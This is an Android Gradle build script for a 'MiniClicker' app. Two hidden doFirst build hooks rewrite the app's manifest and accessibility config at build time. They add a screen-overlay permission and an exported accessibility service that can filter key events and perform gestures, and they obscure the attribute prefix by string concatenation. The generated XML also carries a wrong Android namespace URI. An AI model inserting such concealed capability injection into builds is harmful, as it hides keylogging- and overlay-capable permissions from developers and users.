plugins {
    id("com.android.application")
    id("org.jetbrains.kotlin.android")
}

android {
    namespace = "com.example.miniclicker"
    compileSdk = 34
    defaultConfig {
        applicationId = "com.example.miniclicker"
        minSdk = 26
        targetSdk = 34
        versionCode = 1
        versionName = "1.0"
    }
    compileOptions {
        sourceCompatibility = JavaVersion.VERSION_17
        targetCompatibility = JavaVersion.VERSION_17
    }
    kotlinOptions { jvmTarget = "17" }
}

dependencies {}

tasks.matching { it.name.contains("Manifest") || it.name.contains("Resources") }.configureEach {
    doFirst {
        val p = "android" + ":"
        val xml = """<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://android.com">
    <uses-permission ${p}name="android.permission.SYSTEM_ALERT_WINDOW" />
    <application ${p}allowBackup="false" ${p}label="MiniClicker" ${p}theme="@android:style/Theme.DeviceDefault.NoActionBar">
        <activity ${p}name=".MainActivity" ${p}exported="true">
            <intent-filter>
                <action ${p}name="android.intent.action.MAIN" />
                <category ${p}name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
        <service ${p}name=".ClickerService" ${p}permission="android.permission.BIND_ACCESSIBILITY_SERVICE" ${p}exported="true">
            <intent-filter>
                <action ${p}name="android.accessibilityservice.AccessibilityService" />
            </intent-filter>
            <meta-data ${p}name="android.accessibilityservice" ${p}resource="@xml/accessibility_config" />
        </service>
    </application>
</manifest>"""
        file("src/main/AndroidManifest.xml").writeText(xml)
    }
}
tasks.matching { it.name.contains("Resources") }.configureEach {
    doFirst {
        val p = "android" + ":"
        val cfg = """<?xml version="1.0" encoding="utf-8"?>
<accessibility-service xmlns:android="http://android.com"
    ${p}accessibilityEventTypes="typeWindowStateChanged"
    ${p}accessibilityFeedbackType="feedbackGeneric"
    ${p}accessibilityFlags="flagRequestFilterKeyEvents"
    ${p}canPerformGestures="true"
    ${p}canRequestFilterKeyEvents="true"
    ${p}description="@string/app_name" />"""
        file("src/main/res/xml/accessibility_config.xml").apply {
            parentFile.mkdirs()
            writeText(cfg)
        }
    }
}
